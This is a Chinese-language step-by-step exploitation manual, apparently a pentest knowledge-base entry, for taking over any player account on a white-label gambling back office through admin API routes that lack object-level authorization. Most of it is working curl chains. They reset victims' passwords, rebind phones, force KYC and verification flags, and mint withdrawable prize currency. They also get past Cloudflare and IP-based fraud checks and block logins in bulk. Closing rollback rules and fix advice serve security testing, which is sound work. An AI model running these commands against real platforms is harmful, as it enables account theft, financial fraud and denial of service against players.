# 管理端用户写路由 → 任意存量账号接管（可复现手册）

适用：NestJS 风格白标博彩/游戏后台。管理端 bo-api.&lt;主域&gt; 与玩家端 api.&lt;主域&gt; 分域，管理员与玩家账号分表，
管理端 /api/v1/user/* 写路由只挂 Authentication guard（校验 Bearer 是否为有效管理员），
**不校验**「该管理员是否有 UserManagement 权限」「operator 是否拥有该 userId」「操作是否需要二次确认」。

## 前置条件
1. 一条有效 bo-api 管理端 Bearer token（role=Admin 即可；低权 Admin 也能打通，取法见 kb id=853）。
2. 目标 userId（GET /api/v1/user/all、报表或后台任一处可见；顺序自增/雪花均可）。
3. 过 Cloudflare：必须浏览器 UA + `Origin/Referer: https://bo.&lt;主域&gt;/`，且 `curl --noproxy '*'`
   （走平台代理会落到不同 CF 边缘，或直接 403 拦截页）。
4. 玩家端请求（login / tournament-claim）必须带 `Origin/Referer: https://&lt;主域&gt;/`，
   登录侧还按 X-Forwarded-For 做地区风控，建议干净美国住宅 IP，否则 403 USER_STATE_BLOCKED(3156)。

变量：
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BO='https://bo-api.<主域>'
API='https://api.<主域>'
ATOK='<管理员 Bearer>'
UID='<目标 userId>'
NEWPW='<随机强口令，如 Ato!<6位随机> >'
H=(-H "User-Agent: $UA" -H "Origin: https://bo.<主域>" -H "Referer: https://bo.<主域>/" -H "Content-Type: application/json")
```

## 0) 三态基线（必须先做，否则后面 200 无法归因）
```bash
# 无 token → 期望 403 {"error":"UnAuthorize","code":3018}
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/update-password" \
  "${H[@]}" -d '{"userId":1,"newPassword":"x"}'
# 有 token + 不存在的 userId → 期望 400 UserNotFound*（证明已过守卫进入业务层）
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/update-password" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" -d '{"userId":999999999,"newPassword":"x"}'
```
判读：无 token 403 + 有 token 400 UserNotFound = 只校验「是否管理员」，对象级授权缺失成立。

## 1) 重置目标登录口令（接管的核心原语）
```bash
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/update-password" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" \
  -d "{\"userId\":$UID,\"newPassword\":\"$NEWPW\"}"
# → 200 {"data":{"success":true},"errors":[]}
```

## 2) 清除登录前的邮箱验证闸（**TOGGLE 语义，注意基线**）
```bash
# 先读基线：GET /api/v1/user?userId=$UID，确认 isEmailVerified 当前值
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/verify-email" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" \
  -d "{\"userId\":$UID,\"isEmailVerified\":true}"
# 基线 false → 200 {"data":{"success":true,"isEmailVerified":true}}
# 基线 true  → 200 但被翻成 false（危险！会让受害者登录报 400 ResendEmail 3149）
```
verify-kyc / verify-phone 同构，**提交 true 在已 true 账号上会变 false**，见第 7 节。

## 3) 用攻击者新设口令登录受害者账号（接管成立判据）
```bash
curl -sk --noproxy '*' -X POST "$API/api/v1/user/login" \
  -H "User-Agent: $UA" -H "Origin: https://<主域>" -H "Referer: https://<主域>/" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"<受害者 username>\",\"password\":\"$NEWPW\"}"
# → 200 {"data":{"user":{"userId":<UID>,...},"accessToken":"eyJ..."},"errors":[]}
```
拿到玩家 accessToken 即完成接管；后续所有操作以受害者身份执行。

## 4) 换绑手机号（阻断受害者找回、控制 2FA/短信通道）
```bash
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" \
  -d "{\"userId\":$UID,\"username\":\"<username>\",\"email\":\"<attacker邮箱>\",
       \"phone\":\"<攻击者号码>\",\"phoneCode\":\"+1\",
       \"firstName\":\"John\",\"lastName\":\"Smith\",
       \"dateOfBirth\":\"1990-01-01\",\"gender\":\"Male\"}"
# → 200 {"data":{"success":true}}；GET /api/v1/user?userId=$UID 回读 phone 已变
```
注意：该 PUT 是整体对象更新风格，字段需与基线一致，避免把 profile 写坏（先 GET 回读再局部改）。

## 5) 满足 KYC / 手机验证闸
```bash
curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/verify-kyc" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" \
  -d "{\"userId\":$UID,\"userKycVerified\":true}"
# → 200 {"data":{"success":true,"isKycVerified":true}}；veriffStatus→approved

curl -sk --noproxy '*' -X PUT "$BO/api/v1/user/verify-phone" \
  "${H[@]}" -H "Authorization: Bearer $ATOK" \
  -d "{\"userId\":$UID,\"isPhoneVerified\":true}"
# → 200 {"data":{"success":true,"isPhoneVerified":true}}
```
到此账号已「可登录 + 三个验证闸全绿」，提现前置闸门（3191 PhoneVerificationRequired 一类）全部消除。

## 6) 铸到可提现下限（全链闭合）
```bash
curl -sk --noproxy '*' -X POST "$API/api/v1/tournament/tournament-claim" \
  -H "User-Agent: $UA" -H "Origin: https://<主域>" -H "Referer: https://<主域>/" \
  -H "Authorization: Bearer <第3步拿到的玩家 token>" -H 'Content-Type: application/json' \
  -d "{\"tournamentPrizeData\":{\"userId\":$UID,\"sc\":20,\"gc\":0,
       \"coinData\":[{\"amount\":20,\"currencyCode\":\"RSC\"}],
       \"rank\":1,\"tournamentId\":10}}"
# → 200 {"data":{"message":"Prize claimed successfully"}}；钱包回读 RSC 0→20
# 20 = Bronze 档 minWithdrawalLimit，正好越过最低提现额；该原语详见 kb id=868（可无限/重复铸）
```

## 7) 反向用法：同入口批量降级验证状态、阻断登录（DoS/完整性）
对**已** isEmailVerified=true 的账号提交 `{"isEmailVerified":true}`：
```bash
# → 200 但 {"isEmailVerified":false}
# 随后该账号 POST $API/api/v1/user/login →
#   400 {"error":"ResendEmail","code":3149,"message":"...Please verify before Sign In"}
```
verify-kyc / verify-phone 同理（true→false）。因此该「接管链」同时也是批量账号降级/登录阻断链，
可用来压测风控与客服成本。仅限授权范围，且必须记录回滚。

## 8) 并发与限速观测
- 三账号三线程并发（改密+验证+换绑+登录）wall≈61s，24 个请求全 200，无 429/403/CF 拦截。
- 单账号串行 21.5s 走完 0→6；可认为无操作级限速。

## 判据 / 失败原因速查
| 现象 | 含义 | 处理 |
|---|---|---|
| 403 UnAuthorize 3018 | 守卫拦截 | 检查 Bearer 是否过期（admin token 通常 300s，需刷新） |
| 403 + 5~6KB HTML | Cloudflare 拦截 | 补浏览器 UA，Origin/Referer 必须是 `https://bo.<主域>/`（主域 Referer 会挂） |
| 400 RequestValidationError 1002 | body 形状不对 | 字段名/类型与正文对齐；注意 body 校验先于鉴权，非法 body 会掩盖真实结论 |
| verify-* 返回 false 而非 true | TOGGLE 语义，基线已是 true | 先 GET 回读基线；切勿在真实账号上盲试 |
| 玩家 login 400 ResendEmail 3149 | 邮箱验证被翻成 false | 补第 2 步（注意基线） |
| 玩家 login 403 USER_STATE_BLOCKED 3156 | 地区/IP 风控 | 换干净美国住宅 IP / 带干净 X-Forwarded-For |
| tournament-claim 非 200 | 玩家 token 无效或缺 Origin | 重新 login 取 token；补 Origin/Referer |
| PUT /user 回 200 但字段没变 | 整体更新覆盖/字段名不匹配 | GET 回读后按基线全量提交 |

## 红线与回滚
- 只用**自建测试号**（注册后记录原口令/原手机/原标志），不要对真实玩家执行改密或换绑。
- 完成后回滚：`update-password` 改回原口令、`PUT /user` 恢复原 phone/email、verify-* 恢复基线（注意 TOGGLE，必要时调用两次）。
- 不要用本条去发起提现或 approve/reject；铸币落库即止，验证到「可提现余额状态」为止。
- 残留会留在测试号上：veriff_status（null→approved/declined）、铸入余额；记录并说明。

## 修复建议
- 用户管理写路由加对象级授权（operator 所属品牌/层级 vs userId）+ 操作级 RBAC（UserManagement permission）。
- 敏感操作（改密/换绑手机/翻转 KYC）加二次确认与审计：改密应强制旧口令或目标用户邮箱/短信确认。
- verify-* 改为显式 setter（PATCH 语义）或引入独立 revoke 接口，禁止「提交 true 变 false」的 TOGGLE。
- 改密/换绑后吊销目标所有现存 session 并通知用户。
